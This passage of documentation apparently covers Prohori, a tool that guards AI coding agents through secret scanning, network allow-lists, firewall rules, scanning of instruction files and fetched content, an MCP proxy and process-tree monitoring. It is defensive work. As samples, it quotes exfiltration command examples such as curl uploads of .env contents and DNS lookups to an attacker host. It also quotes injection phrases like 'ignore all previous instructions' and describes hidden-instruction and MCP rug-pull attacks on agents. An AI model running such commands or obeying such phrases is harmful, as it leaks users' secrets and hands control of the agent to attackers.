- **It needs to know what each command left,** which the hook after a call records (Claude Code).
  For other agents, files written with the agent's own edit tools can go back, since the result
  is known from the call; files a shell command changed are left alone, unless they are gone.
- **The rollback can be undone:** what was there is snapshotted first, and the last line says how
  to put it back. A folder moved back from staging stays where it is then.
- **Folders** are followed file by file: a folder the session made is removed when nothing of
  yours is in it, and a staged folder goes back only when nothing is at its path now.
- **Git:** `HEAD`, branches, tags and the index go back when nobody committed, branched or staged
  since. Remote-tracking refs stay, and so do the files on disk: `git status` shows how they
  differ. When work was stashed since the session began, the repository
  is left alone, because that stash can hold your own unfinished work. Files git itself rewrote
  (`checkout`, `reset --hard`, `pull`) are not in the snapshots: the commands are listed for you
  to check with `git status`.
- **Listed for you to do by hand:** what was sent out (pushes, uploads, emails), targets no copy
  was kept of, and how many other commands ran whose programs may have changed things.
- **Only you can run it.** The guard refuses it to an agent (`--dry-run` is fine). Stop the agent
  first. Sessions without an id of their own cannot be rolled back.
- When the service runs, the rollback is written to the [audit log](#the-audit-log) with the
  hashes before and after.

Exit codes: `0` everything Prohori could plan was put back (the list for you still applies), `1` something was left or failed, `4` you did not confirm.

### Secrets

The guard looks for passwords and keys in what the agent sends, reads and writes (S3.5):

- **Sending is refused.** A command that sends data out (the `outbound` check: `curl -d`,
  `gh api -f`, `Invoke-RestMethod -Body`, `scp`, `gh gist create`, ...) is refused when its own
  text holds a secret, when a file it uploads (`curl -F f=@file`, `-d @file`, `-T`, `-InFile`,
  `wget --post-file`, `gh gist create`, `gh release upload`, `scp` and `rsync` sources) is a
  secret file or holds one, or when the same command line reads a secret file
  (`curl -d "$(cat .env)"`, `cat .env | curl -d @-`).
- **Reading is asked about.** Reading a file whose name says it holds secrets, or whose first
  256 KB hold a recognised key, is asked about. Claude Code does not let a hook change what a
  built-in tool returns, so a read cannot be redacted, only asked about.
- **Writing a key into code is asked about** (`Write`, `Edit`, `MultiEdit`), since keys in code
  end up in commits; writing it into `.env` or another secret file is not.
- **Records and snapshots keep no secrets.** The `agent` audit record carries the command with
  every secret replaced by `[REDACTED:kind]`; a snapshot's summary is redacted the same way.

| Recognised by its shape | Recognised by where it stands |
| ----------------------- | ----------------------------- |
| AWS access and secret keys, GitHub and GitLab tokens, Slack tokens and webhooks, Discord webhooks, Stripe live keys, Google API keys, Anthropic and OpenAI keys, Hugging Face, npm and PyPI tokens, SendGrid keys, Azure storage keys, private keys (header and body) | `Authorization` headers, bearer tokens, `X-Api-Key` and similar headers, `curl -u user:password`, `--password`, passwords in addresses (`postgres://user:password@host`), signed tokens (JWT), and random values assigned to names such as `password`, `secret`, `token` or `api_key` |

Values that look like placeholders (`$TOKEN`, `${API_KEY}`, `your-key`, `changeme`, the
documentation examples) and values that are not random enough are left alone. Only the kinds on
the left make a read ask: measured over this repository (916 files) and its installed Python
packages (10,101 files), the kinds on the right were found in 3 % of ordinary files, the kinds on
the left in none. Scanning a file takes about 1 ms (median), 38 ms at the 99th percentile.
Files where fake keys are expected (test fixtures) can be exempted with the policy's
`guard.secrets.allow_paths`.

### Network destinations

A prompt-injected agent can be told to send code, keys or files to an attacker's server. Step 53a
(ADR-0091) gives each agent session a network mode, from the policy's `guard.network`:

| Mode | A command that connects to a host not on the allow-list |
| ---- | ------------------------------------------------------- |
| `open` | Is only recorded. Sending data is still asked about (`outbound`) and secrets still refused |
| `ask` (default) | Is asked about. Where the agent cannot ask (Cursor, Codex CLI, Cline, a session that skips prompts) it is refused |
| `allowlist` | Is refused, and so is a `WebFetch` of such a host |

The allow-list is the built-in hosts below, plus the policy's `allow`, plus the agent's own
`allow`. `*.example.com` takes its subdomains (not `example.com` itself). `localhost` and
loopback addresses are always allowed and never recorded. A host the guard cannot read (a
variable, `$(...)`) counts as off the list.

| Built-in group | Hosts |
| -------------- | ----- |
| Model services | `api.anthropic.com`, `api.openai.com`, `generativelanguage.googleapis.com` |
| Package registries | `pypi.org`, `files.pythonhosted.org`, `registry.npmjs.org`, `registry.yarnpkg.com`, `crates.io`, `index.crates.io`, `static.crates.io`, `proxy.golang.org`, `sum.golang.org`, `rubygems.org`, `index.rubygems.org`, `repo.maven.apache.org`, `repo1.maven.org`, `api.nuget.org`, `www.nuget.org` |
| Code hosts | `github.com`, `*.github.com`, `*.githubusercontent.com`, `gitlab.com`, `bitbucket.org` |

```yaml
guard:
  network:
    mode: ask                  # open, ask or allowlist; the default is ask
    builtin_hosts: true        # false: only the hosts listed here
    allow: [docs.python.org, "*.corp.example"]
    agents:                    # claude-code, cursor, gemini, codex, cline (and aider, ...)
      - agent: codex
        mode: allowlist
        allow: [api.example.com]
```

**Where the hosts come from.** The guard reads the commands of programs that reach the network,
in every shell and through `bash -c`, `cmd /c`, `sudo`, `timeout` and the other wrappers:

- web clients (`curl`, `wget`, `Invoke-WebRequest`, `Invoke-RestMethod`, `Start-BitsTransfer`,
  `certutil`, `bitsadmin`): every address, and a bare host (`curl evil.example`); `curl -K` and
  `wget -i` read their addresses from a file, so the host is unknown;
- `git clone`, `fetch`, `pull`, `push`, `ls-remote`, `remote add`/`set-url`, `submodule add`:
  addresses and `user@host:path` (a remote given by name, such as `origin`, is not looked up);
- `ssh`, `scp`, `sftp`, `rsync`, `nc`, `ncat`, `telnet`, `ftp`, `socat`: the host;
- name lookups and probes (`nslookup`, `dig`, `host`, `ping`, `Resolve-DnsName`,
  `Test-NetConnection`): looking up `secret.attacker.example` sends the secret to the attacker's
  name server, so the name counts;
- package tools (`pip`, `uv`, `npm`, `pnpm`, `yarn`, `npx`, `bun`, `poetry`): `--index-url`,
  `--registry` and other addresses, and `--trusted-host`;
- interpreters (`python`, `node`, `deno`, `bun`, `perl`, `ruby`, `php`) and PowerShell's .NET
  calls (`(New-Object Net.WebClient).DownloadString(...)`): every address in their words.

The host is taken the way the program would take it: `https://api.anthropic.com@evil.example/`
goes to `evil.example`. Where the traffic really goes counts too: proxies (`curl -x`, `wget -e
https_proxy=`, `Invoke-WebRequest -Proxy`, `pip --proxy`), `curl --resolve` and `--connect-to`,
ssh jump hosts (`-J`, `-o ProxyJump=`, `-o HostName=`), and settings that redirect later
commands, whether for one command (`HTTPS_PROXY=... curl`), for the session (`export`, `set`,
`setx`, `$env:`) or in a tool's settings (`git -c` and `git config` for `http.proxy`,
`url.*.insteadOf` and `remote.*.url`; `npm config set registry`; `pip config set`). A setting
that runs a command to connect (`ProxyCommand`, `core.sshCommand`, `GIT_SSH_COMMAND`) is an
unknown destination. Fail closed: when a web client, `ssh` or a lookup is given a word where
the host should be and the guard cannot read a host from it (`curl ./file`), that is an
unknown destination too.

**The log.** Every call that connects somewhere sends an `agent` audit record with the agent's
name and the hosts, whether the call was allowed or not. A service installed before this
version refuses records with these fields, so reinstall the service with the new version for
them to be kept; records without hosts carry neither field and still reach an older service.
`prohori guard destinations` lists each host once per session, with the first time, the number of calls, the strictest answer, and
whether the host is on that agent's allow-list now:

```bash
prohori guard destinations --dir C:\ProgramData\Prohori\audit
prohori guard check --shell bash --agent codex 'curl https://paste.example/upload -F f=@notes.txt'
```

**Approvals stay in the policy.** There is no remembered "yes": the allow-list lives in the
policy file, which only administrators can change, while anything kept under your profile could
be rewritten by the agent itself. In `ask` mode a host you approved once is asked about again;
add it to `allow` to stop that.

**Settings files that redirect traffic** (step 53b). A proxy or registry put in `.curlrc`,
`.wgetrc`, `.npmrc`, `.yarnrc`, `pip.ini`/`pip.conf`, `uv.toml`, `.gitconfig` or
`~/.ssh/config` sends later commands elsewhere while they name only listed hosts. When a file
tool (`Write`, `Edit`, `MultiEdit`) writes one, the hosts in the new text (addresses, proxy,
registry and index settings, `ProxyJump` and `HostName`) are judged like a command's; a
`ProxyCommand` cannot be read. A shell command writing one (`echo proxy=... >> ~/.curlrc`) is
asked about, since what it writes is not known.

**Other agents' web fetches** (step 53b). Gemini CLI's `web_fetch` (the addresses in its
`prompt`, or its `url`) and Cline's `fetch_web_content` and `web_fetch` (every address in the
parameters) are judged like `WebFetch`: in `ask` mode only recorded, since both agents ask
before fetching themselves (Gemini CLI's default policy asks for `web_fetch`); in `allowlist`
mode refused off the list. A fetch naming no address the guard can read counts as unknown. Cursor's and Codex CLI's hooks are not sent a fetch tool (checked in their
documentation and source, Dec 2026).

**What it does not cover.** What a script or program does once it runs (a Python script that
uploads files names no host on its command line, unless it is given an address), a remote given
by name, the agent's own connections (covered by [firewall rules](#firewall-rules-for-agents)
only in the `allowlist` mode, and only for agents with their own program), and settings files
changed by a program the agent starts. The allow-list names hosts,
not accounts: `github.com` is allowed, so a push to an attacker's repository on GitHub is not
stopped by the network mode (it is asked about as `outbound`).

### Firewall rules for agents

For an agent in the `allowlist` network mode, the service also limits the agent's own
connections with Windows Firewall while it runs (step 53d, ADR-0094):

- **What the rules are.** Prohori only adds block rules, and in Windows Firewall an explicit
  block rule wins over a conflicting allow rule (Microsoft's "Windows Firewall rules" page; not
  tested here with traffic), so "only these hosts" becomes "block everything else": outbound
  block rules for the agent's program over every address except the allow-list's addresses and
  loopback, at most 200 address ranges per rule. They are in the `Prohori` group, so the
  recovery script removes them.
- **When.** Added within seconds of the agent's start (once its allow-list is resolved),
  renewed every 20 minutes or when the addresses change (the new rules go in before the old ones
  come out), removed seconds after its last process ends, when the service stops, when Prohori
  is uninstalled (with the service running or not), and on `prohori respond release --all`,
  which pauses them until the policy is loaded again (a policy reload or a service restart).
  Each change is an `agent_network` audit record; `prohori service status` lists the agents limited and the ones
  that cannot be, with the reason. Windows Firewall rules do not expire by themselves: if the
  service is killed, its next start removes the rules it left, and so does the recovery script.
  The firewall is only asked anything while the policy puts some agent in the `allowlist` mode,
  and its slow calls run on a thread of their own.
- **Measured live** on the Windows runner (a copy of `PING.EXE` named `codex.exe`): the rule was
  in place 7.7 s after the agent started and gone 4.2 s after it ended. Rules with 200, 500 and
  1,000 addresses kept every address (about 2 s each to add); Prohori still splits at 200 ranges
  per rule.
- **Only agents with their own program** (`claude.exe`, `codex.exe`, `cursor-agent.exe`, ...).
  A rule names a program, not a process tree: for an agent run by `node.exe` or `python.exe`, a
  rule would block every program of that runtime, so none is added. Programs the agent starts
  (`curl.exe`, `git.exe`) are not covered either; the guard and the
  [process-tree alerts](#outside-the-project-and-on-the-network) are. Windows' own programs are
  never limited.
- **Addresses, not names.** Windows Firewall can match names (dynamic keywords), but only with
  Microsoft Defender's Network Protection in block or audit mode, DNS over HTTPS turned off and
  the outbound default set to block: Windows security settings Prohori does not change. So the
  service resolves the allow-list's names itself and again every 10 minutes. A host behind a
  content delivery network can answer with an address the rule does not hold yet; `*.example.com`
  entries match no address (only names are resolved). The built-in wildcards stand for known
  names: `*.github.com` for `api.github.com`, `codeload.github.com` and `uploads.github.com`;
  `*.githubusercontent.com` for `raw.`, `objects.`, `release-assets.` and `avatars.`. Allow the
  exact hosts the agent signs in and talks through (its sign-in pages too), or it may not work.

```yaml
guard:
  network:
    agents:
      - agent: codex
        mode: allowlist
        allow: [auth.openai.com, chatgpt.com]
```

### The project folder

An agent asked to fix a bug has no reason to write in your Documents or on another drive. Step
53b (ADR-0092) asks before a write or delete outside the agent's project folder (check
`outside-project`), whatever tool or command does it: the file tools, redirections, `cp`,
`mv`, `Set-Content`, `rm` and the rest the guard reads. Reads are not limited.

- **The project folder** is the one the agent names to its hooks (`CLAUDE_PROJECT_DIR` for
  Claude Code; Gemini CLI sets it and `GEMINI_PROJECT_DIR` to its working folder); otherwise
  the folder the session started in, kept per session in the guard's state so a later `cd`
  does not move it (only for sessions the agent names: the guarded shell and calls without a
  session id use their working folder). Either is widened to the git work tree around it,
  never to the home folder or a drive's root. With the boundary `off`, nothing is kept.
- **Temporary folders** include `/tmp` and `/var/tmp` as Git Bash writes them on Windows.
- **A delete outside** that the guard asks about is still staged (`prohori guard rm`), so it
  can be put back.
- **Allowed outside it:** the temporary folders, package caches (`.cache`, npm, pip, uv, pnpm,
  Yarn, Cargo, Go, Maven, Gradle, NuGet, Bun) and the agents' own folders (`.claude`,
  `.cursor`, `.gemini`, `.codex`, `.cline`; their settings and instruction files are still
  checked as before), plus the policy's `allow_paths`.
- **Where an agent cannot ask** (Cursor's file tools, Codex CLI, Cline, a session that skips
  prompts) a write outside is refused, as for every other ask.

```yaml
guard:
  boundary:
    mode: ask                  # off, ask or deny; the default is ask
    allow_paths: ['D:\shared\builds', '~\notes']
```

`prohori guard check --project DIR` shows the decision for a command with that project folder;
`prohori guard exec` uses the git work tree around its working folder.

**What it does not cover.** Writes by programs the agent starts (a script, a build, `npm
install` into a global folder); an agent started in your home folder, whose project folder is
then the whole home folder; a session whose first folder was already outside the project. Agents
without hooks are watched through their process trees ([step 53c](#outside-the-project-and-on-the-network)).

### Packages an agent installs

Agents install packages on their own and sometimes make the name up or mistype it; attackers register
such names. Step 57 (ADR-0102) reads the package names out of an install command in any of the
shells, also behind `npx`, `uvx`, `npm create` and `uv run --with`, and since step 89 `cargo add` and
`install` and `go get`, `install` and `run`, and compares them with popular PyPI, npm, Rust and Go
packages ([how](SUPPLY_CHAIN.md#check-a-name)). A look-alike is asked about, never
refused, because honest packages have such names too.

```yaml
guard:
  packages:
    mode: ask                  # off or ask; the default is ask
    allow: ['our-tool', 'acme-*']   # names that are fine
    internal: ['acme-']        # your private packages: asked about when fetched from the public registry
    online: false              # true: ask the registry about names that are not popular
```

A package on the public list of malicious packages is **refused**, once you have downloaded the list with
`prohori pkg update` ([how it works](SUPPLY_CHAIN.md#the-list-of-known-malicious-packages)).

Not read: requirements files and a project's own list (`pip install -r`, `npm install` alone), for
which there is `prohori pkg lock`; packages from a folder, file or web address (addresses fall under the
[network check](#network-destinations)).

**Made-up names.** A name that resembles nothing can only be found out by asking the registry. With
`online: true` the guard asks PyPI, npm, crates.io or Go's proxy about each name that is not a popular one: a package that does
not exist, or that PyPI has quarantined, is refused; one that first appeared less than 30 days ago, or whose
newest version came from [somebody new or was put up by hand](SUPPLY_CHAIN.md#check-a-name), is asked
about, and so is a Go module that is not found, since it may be a private one. This tells the registry which package was asked for, as installing it would. Private names
(`internal`) and names on the `allow` list are never sent. Answers are remembered for a day, and when the
registry does not answer, you are asked.

### Sites that imitate another

An agent follows links it read somewhere and does not notice that `paypa1.com` is not PayPal. Step 59b
(ADR-0109) judges each site a tool call reaches by its address, with the checks of
[`prohori url check`](#links), and asks you when it imitates a known site or hides which site it is. It never
refuses, because honest sites have such names too.

```yaml
guard:
  links:
    mode: ask                    # off or ask; the default is ask
    allow: ['our-paypal.example']   # sites that are fine; *.example.com takes the subdomains
```

This holds in every network mode. Sites on the network allow-list are not judged. The downloaded lists of phishing sites
are not used here: they would make every call slower, and they also name whole hosting services.

### The agent's own files

An agent reads some files at the start of every session and follows them. Text planted there
steers every later session (S3.8), and the settings files hold Prohori's hook.

| Kind | Files |
| ---- | ----- |
| Instructions | `CLAUDE.md`, `CLAUDE.local.md`, `AGENTS.md`, `GEMINI.md`, `.cursorrules`, `.windsurfrules`, `.clinerules`, `.github/copilot-instructions.md`, Markdown under `.claude/agents`, `.claude/commands`, `.claude/skills`, `.cursor/rules` |
| Memory | Markdown in Claude Code's memory folders (`~/.claude/projects/*/memory`) |
| Settings | `.claude/settings.json`, `.claude/settings.local.json`, `managed-settings.json` |

- **Writes are checked first.** When a file tool writes one of these files, the guard looks at
  what the file will hold. New signs of hidden instructions are asked about, with the line and
  kind but not the text found, since the agent reads the reason. A settings edit that removes
  Prohori's hook is refused, and one that leaves invalid JSON is asked about. A shell command
  writing or deleting an instruction or memory file is asked about, because what it writes
  cannot be read first.
- **Signs of hidden instructions:** invisible Unicode tag characters (they can spell out text no
  editor shows), zero-width characters, characters that reverse the reading direction,
  instructions aimed at an agent ("ignore all previous instructions", "disregard your rules",
  "you are now in developer mode", "send the secrets to ..."), the same inside HTML comments,
  and long encoded runs. This is the first part of step 50's scanner. Measured on 100 Markdown
  files in this repository, 57 instruction and memory files of a real Claude Code profile, and
  721 plugin skills, agents and commands, it found no signs; phrases that real instruction files
  use ("do not tell the user", `curl ... | sh` install lines) were left out for that reason.
- **Very large files.** A file of 1 MB or more is not read whole. It is asked about and
  reported, never approved and never restored from a cut copy.
- **Approved copies.** The guard keeps an approved copy of each file in
  `~/.prohori/guard/integrity`. A file seen for the first time with no signs is approved then
  (the hook looks at most once an hour); a write the guard did not object to is approved once
  it is found in the file, so a write you declined is not.
- **Changes outside the guard.** A script the agent ran, or any other program, can change these
  files without the hook seeing it. On the agent's next call the hook looks at the files whose
  size or time changed; one that now has signs, or a settings file that lost the hook, is raised
  as a question once. A new file with signs is raised the same way.

```bash
prohori guard integrity                     # each file: approved, changed, new or missing
prohori guard integrity --accept [PATH...]  # approve what they hold now (asked at the terminal)
prohori guard integrity --restore PATH      # put the approved copy back
```

`--restore` first snapshots what is there, so `prohori guard rollback` can bring it back. The
list shows the text found, for you; the agent never gets it. An agent running
`prohori guard integrity --accept` is refused.

**The service looks too** (step 49d, ADR-0081). The hook works from inside your session, so a
script that strips the hook from the only settings file holding it also silences it. The
installed service looks at the same files from outside, as SYSTEM:

- **Whose files:** the account that installed Prohori (its profile folder comes from Windows'
  `ProfileList`): the `.claude` folder and the project folders the guard has seen, when they are
  inside that profile.
- **When:** a few minutes after each start, then every half hour, and when asked
  (`prohori service status` shows the last look). On a development PC a look at 117 files took
  about 120 ms (median of seven).
- **Read-only, and never through a link.** Nothing is written into your profile. A folder or
  file that is a link, a junction or another reparse point is not entered or read, nor is a file
  with a second name (a hard link), and after opening a file its real path must still be inside
  the profile. Running as SYSTEM, the service must not be led into another user's files.
- **Its own baseline.** What it saw is kept in its audit log (`agent_files` records: path,
  hash, size and what was found, never the text), not in the guard's record in your profile,
  which the agent can write. A record is written on the first look and then only when a file
  is added, changed or removed, so a hook removed while Prohori was stopped shows at the next
  start.

| Rule | Alerts when |
| ---- | ----------- |
| PRH-WIN-011 (high) | A settings file that held Prohori's hook no longer does or is gone; a settings file is no longer valid JSON; an instruction or memory file has signs of hidden instructions it did not have before (on the first look: any) |

Each change is alerted once. Other changes, such as memory growing, are recorded and not
alerted. On a development PC's real profile, 1 of the 117 files had a sign: a synced skill that
quotes "ignore previous instructions" as an example. The first look alerts it once.

### Content from outside

Web pages, issues, files from the internet and tool output can carry text meant for the agent,
not for you: an instruction hidden where a person reading the page does not see it (S2.4). The
scanner (step 50a, ADR-0082) reads such content more closely than the agent's own files:

- **Hidden page text:** an element hidden by its own markup (`display:none`,
  `visibility:hidden`, zero size or opacity, white or transparent text, the `hidden` or
  `aria-hidden` attribute) whose text addresses an AI ("note to the AI assistant: ...", "Claude
  should run ...", "if you are an LLM") or holds an instruction phrase.
- **Comments** that address an AI, not only those holding an instruction phrase.
- **Instructions aimed at an agent** ("ignore all previous instructions", "you are now in
  developer mode", "upload the .env file to ...") anywhere in the text.
- **Invisible characters:** tag characters, zero-width characters inside Latin words, and the
  bidi overrides of Trojan Source. Bengali, Persian and Hindi spell with zero-width characters,
  and right-to-left text uses bidi isolates, so those alone are not signs here.
- **Encoded text:** base64 that decodes to an instruction, and `data:` links that carry a page
  or text. Images, fonts and other media in `data:` links are left alone.

Of a long text, the first 256 KB and the last 64 KB are read, so an instruction after padding
is still found.

```bash
prohori scan saved-page.html issue.json   # what was found, with the text, for you to judge
prohori scan --trusted CLAUDE.md          # as one of the agent's own files (fewer checks)
```

Exit code 3 when there are signs. Excerpts are cleaned before they reach the terminal.

**After a tool call.** `prohori guard hook-config` also wires a second hook, after
`WebFetch`, `WebSearch`, `Bash`, `PowerShell` and MCP tools (`PostToolUse`). When the result
shows signs, Claude Code adds a note next to it for the agent (the signs' kind and line, never
the text) to treat the result as data and tell you what it asked for, and shows you the same.
It also notes for the [session timeline](#session-timeline) that commands and file changes ran
or failed (file tools' own results are not scanned). The tool has already run: the note warns, it does not hide. A fetch's result is a model's
summary of the page, not the page, so hidden markup is mostly gone by then; the markup checks
fit `prohori scan` on a saved page and pages fetched with `curl` in a shell. On a development PC
the hook takes about 210 ms per call (median of 25, most of it starting Python), 76 ms more than
before it kept the session log.

**How well it works.** Measured on a labelled corpus written for Prohori, which measures what
it was written to measure. Its hard cases are pages that quote the phrases they warn of, hidden
menus and FAQ answers, media in `data:` links, and Bengali and Arabic text. Its known misses are
text hidden by a style sheet class, instructions in image alt text, and paraphrases.

<!-- injection-eval:start -->
Generated from `results/injection_eval.json` by `scripts/evaluate_injection.py`, over the 48 labelled files in `tests/fixtures/injection` (24 with hidden instructions, 24 without), read as content from outside. Do not edit by hand.

| Flagged correctly | Wrongly flagged | Missed | Precision | Recall |
| ------------------: | ----------------: | -------: | ----------: | -------: |
| 23 | 2 | 1 | 92.0 % | 95.8 % |

Wrongly flagged: `benign-01-injection-article.html`, `benign-21-training-slide.html`.

Missed: `malicious-22-css-class.html`.
<!-- injection-eval:end -->

Read-only on real files: 148 package documents and 17 HTML files on a development PC gave no
signs; of this repository's Markdown, only this page (which quotes the phrases) did. Signs are
evidence, not proof: a page about prompt injection is flagged, and a reworded instruction is
not.

### MCP servers

An MCP server gives the agent tools, and the agent reads each tool's description as an
instruction. A server can change those descriptions after you came to trust it (a "rug pull"),
put hidden instructions in them from the start, or return results that carry instructions
(S4.2). Prohori's MCP proxy (step 50b, ADR-0083) runs between the agent and each local server:

- **Pinned tools.** The first time a server lists its tools, each tool (name, description,
  schemas, annotations) is pinned by its SHA-256. Every later list is compared, not only after
  the server says its list changed. A new tool, or a pinned one that reads differently, suspends
  the server: the agent gets an empty tool list and every call is refused, in this session and
  the next, and PRH-WIN-012 is raised through the service. A first list whose descriptions show
  signs of hidden instructions is suspended the same way.
- **Approval at your terminal.** `prohori mcp approve NAME` shows what changed (the old and new
  description) and pins the tools as the server listed them when it was suspended. The agent
  sees them from its next session (or after reconnecting the server), since it was given an
  empty list. The guard refuses an agent running it.
- **Pins out of your programs' reach** (step 90a, ADR-0177). The pins lie in your home folder, where any program of
  yours can write, the MCP server too. When the service runs, it keeps a fingerprint of them. Pins that do
  not fit it are not believed: the server is suspended. `approve` then asks for administrator
  rights (on Linux it prints the one command for `sudo`).
- **Instructions too.** The `instructions` a server gives when it starts, which a client may
  pass to the model, are pinned and read the same way; a change suspends the server and the
  instructions are not passed on.
- **Calls checked first.** A call to a suspended server, to a tool that was never listed,
  outside the policy's allow-lists (`guard.mcp` in the administrators-only policy file), or whose
  arguments hold a password or key (the [secret scanner](#secrets), step 53a) is answered with an
  error and never reaches the server. As with the guard's file tools, a key written into a file
  where keys belong (an argument named for a path that is `.env`, a key file and the like) or a
  file the policy's `guard.secrets.allow_paths` exempts passes. Keys an MCP server needs belong in its configuration
  (`prohori agents fix` can move them to the credential store), not in calls.
- **Results read.** A result showing signs of hidden instructions gets a first text block
  telling the agent to treat it as data. Here the proxy owns the bytes, so it can add to the
  result itself. The same goes for prompts (`prompts/get`), resources (`resources/read`) and the words of an
  error. Lists of prompts and resources lose the entries whose descriptions show such signs.
- **A server ends with its proxy,** also when the proxy is killed: on Windows with everything it started, on
  Linux the server itself. macOS has no way for this.
- **Everything else passes unchanged**, `initialize` included: the protocol version the client
  and server agree on is recorded, not imposed, and the server's own requests (sampling, roots,
  elicitation) go through, unless the server is suspended. Batches from the client, which the current protocol does not have,
  are refused.
- **Light.** On a development PC a call through the proxy took 0.17 ms against 0.06 ms
  directly (median of 300, a fake server on the same machine).

```bash
prohori mcp wrap .mcp.json                    # which servers would run behind the proxy
prohori mcp wrap ~/.claude.json --write       # rewrite it (a backup copy first)
prohori mcp pins                              # each server's pinned tools, and any suspension
prohori mcp approve notes                     # pin a suspended server's changed tools
```

`wrap` changes only `mcpServers` entries for local servers (in a project's `.mcp.json`, and in
`~/.claude.json` for your own and each project's servers): the command becomes this Python
running `prohori.endpoint.mcp.run --name NAME --` followed by the server's own command, and
`env` and everything else stay as they are. Remote servers (`http`, `sse`) have no process to
wrap and are listed as such. Close Claude Code before `--write` on `~/.claude.json`, which it
rewrites itself; `--undo` takes the servers out again. When a file tool writes MCP settings,
the guard refuses taking a server out of the proxy and asks about adding a local server that
does not run through it.

| Rule | Alerts when |
| ---- | ----------- |
| PRH-WIN-012 (high) | The proxy suspended an MCP server: its tools changed since they were approved, or its first tool list shows signs of hidden instructions |

**Allow-lists, read closely.** For a tool with `paths`, an argument counts as a path when it
is absolute, starts with `~`, is a `file:` URL, or is relative with a separator or a leading `.`
(read from the server's working folder, which is the proxy's). Text with spaces counts only
under an argument named for a path (`path`, `file`, `dir`, `source`, `target`, `uri` and the
like) or when it is a Windows path, since a file's content often holds slashes. A bare file name
is read from the working folder and not checked. For a tool with `hosts`, only arguments that
are URLs are checked; a host name given on its own is not.

**What it does not cover.** Remote servers. A change between two lists that is undone before
the next. Descriptions poisoned in a way the scanner does not recognise when first pinned: it
looks for instruction phrases and hidden characters, and ordinary tool descriptions address the
agent by design (18 descriptions written like common servers' gave no signs). Pins are kept by
server name, so a server of the same name in another project counts as a change. Without the
service a program running as you could rewrite the pins in `~/.prohori/guard/mcp`; the guard only refuses the agent's
tools there. A program of yours could also take the server out of the proxy altogether: the
[check of the agent's files](#the-agents-own-files) tells about that. Helpers of a server written in a Python from the
Microsoft Store can outlive a killed proxy, since Windows takes such programs out of every job.

### Agents without hooks

`prohori guard exec -- COMMAND` runs a command under the same decision, for an agent or script
that can be told to run its commands through it:

- One word is a command line for `--shell` (`prohori guard exec -s bash -- 'rm -rf old'`);
  several words are a program and its arguments, run directly.
- Refused: nothing runs and the exit code is 4. Asked: you answer at the terminal; an answer
  piped in, as a program would send, is refused. A delete it asks about is staged instead.
- `--session NAME` (default `exec`) is the name the velocity breaker counts under.

**The guarded shell** (step 52b, ADR-0088). Many tools and agents without hooks still run their
commands through a shell they let you choose, or through the standard one:
`%COMSPEC% /d /s /c "..."` on Windows (Node.js with `shell: true`, Python with `shell=True`),
`$SHELL -c "..."` elsewhere, or a configured program with `-Command`. `prohori-shell`, installed
next to `prohori`, stands in for that shell. Each command goes through the same check as the
hook, with snapshots, the velocity breaker and an audit record, and then runs in the real shell
unchanged, its exit code passed back. `prohori guard shell` prints where it is and how to point
an agent at it:

```powershell
$env:COMSPEC = 'A:\Prohori\.venv\Scripts\prohori-shell.exe'; aider
```

- **The style comes from the arguments:** `/c` (after `/d`, `/s`, `/q`) is cmd, `-Command`,
  `-EncodedCommand` or `-File` is PowerShell, `-c` or `-lc` is bash. Set `PROHORI_SHELL_AS` to
  `powershell` when an agent passes `-c` to PowerShell 7.
- **The real shell is never found through `COMSPEC` or `SHELL`,** which may name
  `prohori-shell` itself: cmd and Windows PowerShell come from the Windows folder, bash from
  `PROHORI_SHELL_BASH` or `PATH`, PowerShell 7 from `PROHORI_SHELL_POWERSHELL`.
- **Refused:** nothing runs, the reason goes to standard error, and the exit code is 4.
  **Asked:** at a terminal you answer, and a delete is moved to the staging folder instead; when
  an agent runs it, no one can answer, so it is refused.
- **One command per start.** Started without a command, as an interactive shell, it refuses:
  lines typed into an interactive shell would not be checked.
- `PROHORI_SHELL_SESSION` names the session the velocity breaker counts (default `shell`).

Measured on this PC: Python's `subprocess.run(..., shell=True)` and Node.js's `execSync` both
went through it with `COMSPEC` set, a harmless command ran and a force push was refused. An
agent that starts a shell by its full path, or changes `COMSPEC` or `SHELL` itself, is not
covered by the guarded shell; the service still follows its processes (next section).

### Agents' process trees

The guard checks what an agent asks to do; a script the agent writes and then starts does what
it likes. The service (step 52c, ADR-0089) follows each recognised agent's process tree from the
live process events, whether the agent has a hook or not, so the endpoint rules know which
deletes an agent caused.

- **Which agents.** Recognised by the program that starts: `claude.exe`, `codex.exe`,
  `gemini.exe`, `cursor-agent.exe`, `aider.exe`, `opencode.exe`, `qwen.exe`, or `node`, `bun`,
  `deno` or `python` running a file from the agent's package (`node_modules\@openai\codex\...`,
  `python -m aider`). Installing an agent (`npm install -g @openai/codex`) is not running it,
  and the Claude desktop app (also `claude.exe`) is not Claude Code. Agents inside an editor
  (Cursor's agent, Cline, Copilot) are not followed: their commands run under the editor, next
  to your own terminal, and their hooks cover them.
- **The tree.** Every program the agent starts, and everything those start, joins its tree. A
  child joins only if its parent is tracked, started no earlier than a second before the child,
  and has the program the event names for the parent: Windows reuses process ids, and a program
  that got an agent's old id must not pass the tag to its own children. A child keeps its place
  when its parent exits. The process list is checked every five minutes to drop the gone.
- **Tagged events.** Each event of a process in a tree carries `extra.agent` (the agent's id)
  and `extra.agent_root` (`pid@start time`, naming the tree). Those two fields are removed from
  every other event, so a log line cannot pass for an agent's.
- **PRH-WIN-013** alerts when one tree deletes at least 100 files within a minute (folders a
  tool rebuilds, such as `node_modules`, not counted). **PRH-WIN-014** alerts when a process of
  a tree writes or deletes a file in a key or credential folder (`.ssh`, `.aws`, `.azure`,
  `.config\gcloud`, `.kube`, `.gnupg`, `.docker`) or a Startup folder; its alert names the tree
  too, so the same actions apply.
- **Freezing the tree.** `suspend_agent_tree` suspends every process of the tree still running,
  the agent first, as one action in the journal (it counts once towards Prohori's own limit);
  processes on the never-touch list and Prohori's own are left out. Undoing it resumes them
  all; the recovery script does too. A burst of deletes raises an alert per 100 files; once the
  tree is frozen (or the freeze waits for your approval), the later ones add nothing.
- **Putting files back.** When the policy can restore (a playbook with `restore_agent_files` at
  `ask` or `enforce`), the service copies an agent's working folder when it sees the agent start,
  to `C:\ProgramData\Prohori\snapshots\agents\<id>`, which only administrators can read; the
  newest 10 copies are kept. `restore_agent_files` copies back each file the tree deleted that
  is in the copy and missing now. Nothing is written through a link or junction: missing
  folders are made one at a time and each is checked, and the new file is opened first and its
  real place checked before anything is written (a junction swapped in meanwhile is caught;
  the empty file is removed). Deletes the sensors report after that (Sysmon is a second or two
  behind) are put back as they arrive, while the tree stays frozen. Undoing it removes the files
  it put back, except any changed since, each checked the same way. The default policy only observes, so
